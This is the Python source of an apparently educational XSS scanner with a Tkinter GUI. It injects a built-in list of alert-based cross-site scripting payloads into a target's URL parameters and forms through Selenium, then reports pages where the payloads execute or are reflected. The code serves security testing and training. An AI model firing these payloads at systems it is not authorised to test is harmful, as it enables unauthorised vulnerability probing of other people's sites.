# -*- coding: utf-8 -*-
"""
Advance XSS Finder — Whitedavid23 Academy
Professional Cybersecurity Training & Research
"""

import time
import logging
import threading
import json
import re
import os
from queue import Queue
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
from datetime import datetime

import tkinter as tk
from tkinter import scrolledtext, filedialog, messagebox, ttk
from PIL import Image, ImageTk

# Selenium
from selenium import webdriver
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.common.by import By
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC
from selenium.common.exceptions import (
    TimeoutException,
    NoAlertPresentException,
    WebDriverException,
    ElementNotInteractableException,
    NoSuchElementException
)

from bs4 import BeautifulSoup
import requests
from requests.packages.urllib3.exceptions import InsecureRequestWarning

# Disable SSL warnings
requests.packages.urllib3.disable_warnings(InsecureRequestWarning)

# Logging
logging.basicConfig(
    level=logging.INFO, 
    format="%(asctime)s - %(levelname)s - %(message)s",
    handlers=[
        logging.FileHandler("xss_scanner.log"),
        logging.StreamHandler()
    ]
)
logger = logging.getLogger("AdvanceXSSF")

# Payloads
XSS_PAYLOADS = [
    '<script>alert("XSS")</script>',
    "<script>alert('XSS')</script>",
    "<img src=x onerror=alert('XSS')>",
    "<svg/onload=alert('XSS')>",
    "<details open ontoggle=alert(1)>",
    "<iframe srcdoc=\"<script>alert('XSS')<\\/script>\"></iframe>",
    'javascript:alert("XSS")',
    '" onmouseover="alert(\'XSS\')"',
    "' onmouseover='alert(\"XSS\")'",
    "<body onload=alert('XSS')>",
    "<input type='text' value='<script>alert(\"XSS\")</script>'>",
    "<a href='javascript:alert(\"XSS\")'>Click</a>",
    "<div style='width: expression(alert(\"XSS\"));'>",
    "<link rel='stylesheet' href='javascript:alert(\"XSS\")'>",
    "<meta http-equiv='refresh' content='0; url=javascript:alert(\"XSS\")'>",
    "<object data='javascript:alert(\"XSS\")'>",
    "<isindex type=image src=1 onerror=alert(\"XSS\")>",
    "<embed src='javascript:alert(\"XSS\")'>",
    "<video><source onerror='alert(\"XSS\")'>",
    "<audio src onerror='alert(\"XSS\")'>",
    "<form action='javascript:alert(\"XSS\")'><input type=submit>",
    "<math><mi//xlink:href='data:x,<script>alert(\"XSS\")</script>'>",
    "<!--<img src='--><img src=x onerror=alert(\"XSS\")//'>",
    "<![CDATA[<img src=']]><img src=x onerror=alert(\"XSS\")//'>",
]

# Globals
results = []
results_lock = threading.Lock()
scanning = False


# ---------------- Browser ----------------
class Browser:
    def __init__(self, headless=True, chromedriver_path=None):
        self.headless = headless
        self.chromedriver_path = chromedriver_path
        self.driver = self._build_driver()
        self._install_early_hook()

    def _build_driver(self):
        options = Options()
        if self.headless:
            options.add_argument("--headless=new")
        options.add_argument("--disable-blink-features=AutomationControlled")
        options.add_argument("--disable-dev-shm-usage")
        options.add_argument("--no-sandbox")
        options.add_argument("--disable-gpu")
        options.add_argument("--window-size=1200,900")
        options.add_argument("--ignore-certificate-errors")
        options.add_argument("--disable-web-security")
        options.add_argument("--allow-running-insecure-content")
        options.add_experimental_option("excludeSwitches", ["enable-automation"])
        options.add_experimental_option('useAutomationExtension', False)
        
        # Use chromedriver path if provided
        if self.chromedriver_path and os.path.exists(self.chromedriver_path):
            service = webdriver.chrome.service.Service(self.chromedriver_path)
            driver = webdriver.Chrome(service=service, options=options)
        else:
            driver = webdriver.Chrome(options=options)
            
        driver.set_page_load_timeout(30)
        driver.implicitly_wait(5)
        return driver

    def _install_early_hook(self):
        js_hook = (
            "Object.defineProperty(window,'xssDetected',{value:false,writable:true});"
            "window.alert=new Proxy(window.alert,{apply:(t,th,args)=>{window.xssDetected=true;}});"
            "window.confirm=new Proxy(window.confirm,{apply:(t,th,args)=>{window.xssDetected=true;}});"
            "window.prompt=new Proxy(window.prompt,{apply:(t,th,args)=>{window.xssDetected=true;}});"
        )
        try:
            self.driver.execute_cdp_cmd(
                "Page.addScriptToEvaluateOnNewDocument",
                {"source": js_hook},
            )
        except Exception as e:
            logger.warning("Hook injection failed: %s", e)

    def get(self, url):
        try:
            self.driver.get(url)
            return True
        except TimeoutException:
            logger.warning("Timeout loading %s", url)
            return False
        except WebDriverException as e:
            logger.error("WebDriver error loading %s: %s", url, e)
            return False

    def close(self):
        try:
            self.driver.quit()
        except Exception as e:
            logger.error("Error closing browser: %s", e)

    def detect_xss(self):
        try:
            alert = self.driver.switch_to.alert
            alert_text = alert.text
            alert.accept()
            return True, f"Alert detected: {alert_text}"
        except NoAlertPresentException:
            pass
        
        try:
            detected = self.driver.execute_script("return window.xssDetected === true;")
            if detected:
                return True, "JS hook detected"
        except Exception as e:
            logger.warning("Error checking JS hook: %s", e)
        
        # Check for reflected payload in page source
        try:
            page_source = self.driver.page_source
            for payload in XSS_PAYLOADS:
                # Simple check for payload reflection
                if payload in page_source and any(c in payload for c in ['<', '"', "'"]):
                    return True, f"Payload reflected: {payload[:50]}..."
        except Exception as e:
            logger.warning("Error checking page source: %s", e)
        
        return False, None


# ---------------- Scanner ----------------
class XSSScanner:
    def __init__(self, url, gui_logger=None, progress_callback=None, chromedriver_path=None):
        self.base_url = url
        self.gui_logger = gui_logger
        self.progress_callback = progress_callback
        self.chromedriver_path = chromedriver_path
        self.session = requests.Session()
        self.session.verify = False
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36'
        })

    def log(self, msg, level="info"):
        if self.gui_logger:
            self.gui_logger(msg, level)
        if level == "info":
            logger.info(msg)
        elif level == "warning":
            logger.warning(msg)
        elif level == "error":
            logger.error(msg)

    def update_progress(self, value, max_value):
        if self.progress_callback:
            self.progress_callback(value, max_value)

    def scan(self):
        global scanning
        scanning = True
        
        try:
            # Test URL parameters
            self.log("Testing URL parameters...")
            self.test_url_params()
            
            # Test forms
            self.log("Testing forms...")
            self.test_forms()
            
            # Test headers and cookies if any
            self.log("Testing headers and cookies...")
            self.test_headers_cookies()
            
        except Exception as e:
            self.log(f"Scan error: {str(e)}", "error")
        finally:
            scanning = False
            self.log("Scan completed.")

    def test_url_params(self):
        parsed = urlparse(self.base_url)
        params = parse_qs(parsed.query)
        
        if not params:
            self.log("No parameters found in URL.")
            return

        total_tests = len(params) * len(XSS_PAYLOADS)
        current_test = 0
        
        for param_name in params:
            for payload in XSS_PAYLOADS:
                if not scanning:  # Check if we should stop
                    return
                    
                current_test += 1
                self.update_progress(current_test, total_tests)
                
                br = Browser(chromedriver_path=self.chromedriver_path)
                try:
                    new_url = self.build_url(parsed, param_name, payload)
                    self.log(f"Testing {param_name} with {payload[:30]}...")
                    
                    if br.get(new_url):
                        time.sleep(1.5)  # Wait for page to fully load
                        vuln, detail = br.detect_xss()
                        if vuln:
                            self.log(f"[VULNERABLE] Parameter: {param_name} | Payload: {payload[:50]}... | Detail: {detail}", "warning")
                            with results_lock:
                                results.append({
                                    "type": "URL Parameter",
                                    "parameter": param_name,
                                    "payload": payload,
                                    "detail": detail,
                                    "url": new_url,
                                    "timestamp": datetime.now().isoformat()
                                })
                except Exception as e:
                    self.log(f"Error testing parameter {param_name}: {str(e)}", "error")
                finally:
                    br.close()

    def test_forms(self):
        try:
            resp = self.session.get(self.base_url, timeout=15)
            if resp.status_code != 200:
                self.log(f"Failed to retrieve page: HTTP {resp.status_code}", "error")
                return
        except Exception as e:
            self.log(f"Request error: {e}", "error")
            return
            
        soup = BeautifulSoup(resp.text, "html.parser")
        forms = soup.find_all("form")
        
        if not forms:
            self.log("No forms found on page.")
            return

        total_tests = len(forms) * len(XSS_PAYLOADS)
        current_test = 0
        
        for form in forms:
            action = form.get("action") or ""
            method = form.get("method", "get").lower()
            
            # Handle relative URLs
            if action.startswith("/"):
                base_url_parsed = urlparse(self.base_url)
                target_url = f"{base_url_parsed.scheme}://{base_url_parsed.netloc}{action}"
            elif action.startswith("http"):
                target_url = action
            else:
                target_url = self.base_url

            inputs = form.find_all("input", {"name": True})
            textareas = form.find_all("textarea", {"name": True})
            selects = form.find_all("select", {"name": True})
            form_fields = inputs + textareas + selects
            
            if not form_fields:
                self.log(f"Form with action '{action}' has no fields with names, skipping.")
                continue

            for payload in XSS_PAYLOADS:
                if not scanning:  # Check if we should stop
                    return
                    
                current_test += 1
                self.update_progress(current_test, total_tests)
                
                br = Browser(chromedriver_path=self.chromedriver_path)
                try:
                    # Navigate to the base page first
                    if not br.get(self.base_url):
                        continue
                    
                    # Prepare form data
                    form_data = {}
                    for field in form_fields:
                        field_name = field.get("name")
                        if field_name:
                            form_data[field_name] = payload
                    
                    self.log(f"Testing form {action} with method {method.upper()} and payload {payload[:30]}...")
                    
                    # Find the form and fill it
                    try:
                        # Try to find the form by its attributes
                        form_xpath = f"//form[@action='{action}']" if action else "//form"
                        forms_found = br.driver.find_elements(By.XPATH, form_xpath)
                        
                        if not forms_found:
                            # If no form found with specific action, try all forms
                            forms_found = br.driver.find_elements(By.TAG_NAME, "form")
                        
                        if forms_found:
                            form_element = forms_found[0]
                            
                            # Fill form fields
                            for field_name, value in form_data.items():
                                try:
                                    field_element = form_element.find_element(By.NAME, field_name)
                                    field_element.clear()
                                    field_element.send_keys(value)
                                except (NoSuchElementException, ElementNotInteractableException):
                                    # Skip fields that can't be interacted with
                                    continue
                            
                            # Submit the form
                            try:
                                form_element.submit()
                                time.sleep(2)  # Wait for submission
                                
                                vuln, detail = br.detect_xss()
                                if vuln:
                                    self.log(f"[VULNERABLE FORM] {method.upper()} {target_url} | Payload: {payload[:50]}... | Detail: {detail}", "warning")
                                    with results_lock:
                                        results.append({
                                            "type": "Form",
                                            "method": method,
                                            "action": target_url,
                                            "payload": payload,
                                            "detail": detail,
                                            "timestamp": datetime.now().isoformat()
                                        })
                            except Exception as e:
                                self.log(f"Error submitting form: {e}", "error")
                    except Exception as e:
                        self.log(f"Error interacting with form: {e}", "error")
                        
                except Exception as e:
                    self.log(f"Form test error: {e}", "error")
                finally:
                    br.close()

    def test_headers_cookies(self):
        # This is a placeholder for header and cookie testing
        # In a real implementation, you would test various headers for XSS
        self.log("Header and cookie testing not fully implemented in this version.")

    @staticmethod
    def build_url(parsed, param, payload):
        params = parse_qs(parsed.query)
        params[param] = [payload]
        return urlunparse(parsed._replace(query=urlencode(params, doseq=True)))


# ---------------- GUI ----------------
class AdvanceXSSFinderGUI:
    def __init__(self, root):
        self.root = root
        self.root.title("Advance XSS Finder — Whitedavid23 Academy")
        self.root.geometry("1000x850")
        self.root.minsize(900, 750)
        
        # Configure style
        self.style = ttk.Style()
        self.style.configure("TButton", padding=6, relief="flat", background="#ccc")
        self.style.configure("Header.TLabel", background="#1e293b", foreground="white")
        
        # Variables
        self.scan_thread = None
        self.scanning = False
        self.chromedriver_path = tk.StringVar()
        # Set default path if it exists
        default_path = r"C:\Users\arvin_w3lnd9\Downloads\Telegram Desktop\AdvanceXSSFinder\AdvanceXSSFinder\chromedriver-win64\chromedriver-win64\chromedriver.exe"
        if os.path.exists(default_path):
            self.chromedriver_path.set(default_path)
        else:
            self.chromedriver_path.set("")  # Use system PATH

        # --- Branding Header ---
        header_frame = tk.Frame(root, bg="#1e293b", height=120)
        header_frame.pack(fill="x")
        header_frame.pack_propagate(False)

        try:
            # Try to load logo (use a placeholder if not available)
            logo_img = Image.open("logo.png") if os.path.exists("logo.png") else Image.new('RGB', (100, 100), color='red')
            logo_img = logo_img.resize((80, 80), Image.LANCZOS)
            self.logo = ImageTk.PhotoImage(logo_img)
            logo_label = tk.Label(header_frame, image=self.logo, bg="#1e293b")
            logo_label.pack(side="left", padx=15, pady=10)
        except Exception as e:
            logo_label = tk.Label(header_frame, text="[Logo]", fg="white", bg="#1e293b", font=("Helvetica", 14))
            logo_label.pack(side="left", padx=15, pady=10)

        text_frame = tk.Frame(header_frame, bg="#1e293b")
        text_frame.pack(side="left", padx=10, pady=10)
        
        title_label = tk.Label(
            text_frame, 
            text="🚀 Advance XSS Finder", 
            font=("Helvetica", 22, "bold"), 
            fg="#38bdf8", 
            bg="#1e293b"
        )
        title_label.pack(anchor="w")
        
        subtitle_label = tk.Label(
            text_frame, 
            text="Powered by Whitedavid23 Academy", 
            font=("Helvetica", 13, "italic"), 
            fg="#f1f5f9", 
            bg="#1e293b"
        )
        subtitle_label.pack(anchor="w")
        
        tagline_label = tk.Label(
            text_frame, 
            text="Professional Cybersecurity Training & Research", 
            font=("Helvetica", 11), 
            fg="#cbd5e1", 
            bg="#1e293b"
        )
        tagline_label.pack(anchor="w")

        # Main content frame
        main_frame = ttk.Frame(root, padding="10")
        main_frame.pack(fill="both", expand=True)

        # URL input frame
        url_frame = ttk.Frame(main_frame)
        url_frame.pack(fill="x", pady=5)
        
        ttk.Label(url_frame, text="Target URL:").pack(side="left")
        self.url_entry = ttk.Entry(url_frame, width=70)
        self.url_entry.pack(side="left", padx=5, fill="x", expand=True)
        self.url_entry.insert(0, "http://testphp.vulnweb.com/search.php?test=query")

        # ChromeDriver path frame
        chromedriver_frame = ttk.Frame(main_frame)
        chromedriver_frame.pack(fill="x", pady=5)
        
        ttk.Label(chromedriver_frame, text="ChromeDriver Path:").pack(side="left")
        self.chromedriver_entry = ttk.Entry(chromedriver_frame, textvariable=self.chromedriver_path, width=70)
        self.chromedriver_entry.pack(side="left", padx=5, fill="x", expand=True)
        
        self.browse_btn = ttk.Button(chromedriver_frame, text="Browse", command=self.browse_chromedriver)
        self.browse_btn.pack(side="left", padx=5)

        # Buttons frame
        button_frame = ttk.Frame(main_frame)
        button_frame.pack(fill="x", pady=10)
        
        self.start_btn = ttk.Button(button_frame, text="Start Scan", command=self.start_scan)
        self.start_btn.pack(side="left", padx=5)
        
        self.stop_btn = ttk.Button(button_frame, text="Stop Scan", command=self.stop_scan, state="disabled")
        self.stop_btn.pack(side="left", padx=5)
        
        self.save_btn = ttk.Button(button_frame, text="Save Report", command=self.save_report, state="disabled")
        self.save_btn.pack(side="left", padx=5)
        
        self.clear_btn = ttk.Button(button_frame, text="Clear Results", command=self.clear_results)
        self.clear_btn.pack(side="left", padx=5)

        # Progress bar
        self.progress = ttk.Progressbar(main_frame, mode="determinate")
        self.progress.pack(fill="x", pady=5)
        
        self.progress_label = ttk.Label(main_frame, text="Ready to scan")
        self.progress_label.pack(fill="x")

        # Log area
        log_frame = ttk.LabelFrame(main_frame, text="Scan Log", padding="5")
        log_frame.pack(fill="both", expand=True, pady=5)
        
        self.log_area = scrolledtext.ScrolledText(log_frame, height=20, width=100, state="disabled")
        self.log_area.pack(fill="both", expand=True)
        
        # Configure tags for colored text
        self.log_area.tag_config("info", foreground="black")
        self.log_area.tag_config("warning", foreground="orange")
        self.log_area.tag_config("error", foreground="red")
        self.log_area.tag_config("success", foreground="green")

    def browse_chromedriver(self):
        path = filedialog.askopenfilename(
            title="Select ChromeDriver Executable",
            filetypes=[("Executable files", "*.exe"), ("All files", "*.*")]
        )
        if path:
            self.chromedriver_path.set(path)

    def log(self, message, level="info"):
        self.log_area.config(state="normal")
        self.log_area.insert(tk.END, f"{datetime.now().strftime('%H:%M:%S')} - {message}\n", level)
        self.log_area.see(tk.END)
        self.log_area.config(state="disabled")
        
        # Also log to console
        if level == "info":
            logger.info(message)
        elif level == "warning":
            logger.warning(message)
        elif level == "error":
            logger.error(message)

    def update_progress(self, value, max_value):
        if max_value > 0:
            percentage = (value / max_value) * 100
            self.progress["value"] = percentage
            self.progress_label.config(text=f"Progress: {value}/{max_value} tests ({percentage:.1f}%)")

    def start_scan(self):
        url = self.url_entry.get().strip()
        if not url:
            messagebox.showerror("Error", "Please enter a target URL.")
            return
            
        if not url.startswith(('http://', 'https://')):
            messagebox.showerror("Error", "URL must start with http:// or https://")
            return
            
        # Validate ChromeDriver path if provided
        chromedriver_path = self.chromedriver_path.get().strip()
        if chromedriver_path and not os.path.exists(chromedriver_path):
            messagebox.showerror("Error", "The specified ChromeDriver path does not exist.")
            return
            
        self.log(f"Starting scan on: {url}")
        if chromedriver_path:
            self.log(f"Using ChromeDriver from: {chromedriver_path}")
        else:
            self.log("Using ChromeDriver from system PATH")
            
        self.save_btn.config(state="disabled")
        self.start_btn.config(state="disabled")
        self.stop_btn.config(state="normal")
        results.clear()
        
        global scanning
        scanning = True
        
        self.scan_thread = threading.Thread(
            target=self.run_scan, 
            args=(url, chromedriver_path), 
            daemon=True
        )
        self.scan_thread.start()
        self.root.after(100, self.check_thread)

    def run_scan(self, url, chromedriver_path):
        scanner = XSSScanner(
            url, 
            gui_logger=self.log,
            progress_callback=self.update_progress,
            chromedriver_path=chromedriver_path
        )
        scanner.scan()

    def check_thread(self):
        if self.scan_thread and self.scan_thread.is_alive():
            self.root.after(1000, self.check_thread)
        else:
            self.scanning = False
            self.start_btn.config(state="normal")
            self.stop_btn.config(state="disabled")
            if results:
                self.save_btn.config(state="normal")
            self.log("Scan completed.", "success")
            self.progress_label.config(text="Scan completed")

    def stop_scan(self):
        global scanning
        scanning = False
        self.log("Scan stopped by user.")
        self.stop_btn.config(state="disabled")
        self.start_btn.config(state="normal")

    def save_report(self):
        if not results:
            messagebox.showinfo("Info", "No findings to save.")
            return
            
        path = filedialog.asksaveasfilename(
            defaultextension=".json",
            filetypes=[("JSON files", "*.json"), ("All files", "*.*")]
        )
        
        if path:
            try:
                report = {
                    "scan_date": datetime.now().isoformat(),
                    "target_url": self.url_entry.get().strip(),
                    "chromedriver_path": self.chromedriver_path.get(),
                    "findings": results
                }
                
                with open(path, "w", encoding="utf-8") as f:
                    json.dump(report, f, indent=2, ensure_ascii=False)
                    
                messagebox.showinfo("Saved", f"Report saved to {path}")
            except Exception as e:
                messagebox.showerror("Error", f"Failed to save report: {str(e)}")

    def clear_results(self):
        self.log_area.config(state="normal")
        self.log_area.delete(1.0, tk.END)
        self.log_area.config(state="disabled")
        self.progress["value"] = 0
        self.progress_label.config(text="Ready to scan")
        results.clear()


def main():
    root = tk.Tk()
    app = AdvanceXSSFinderGUI(root)
    root.mainloop()


if __name__ == "__main__":
    main()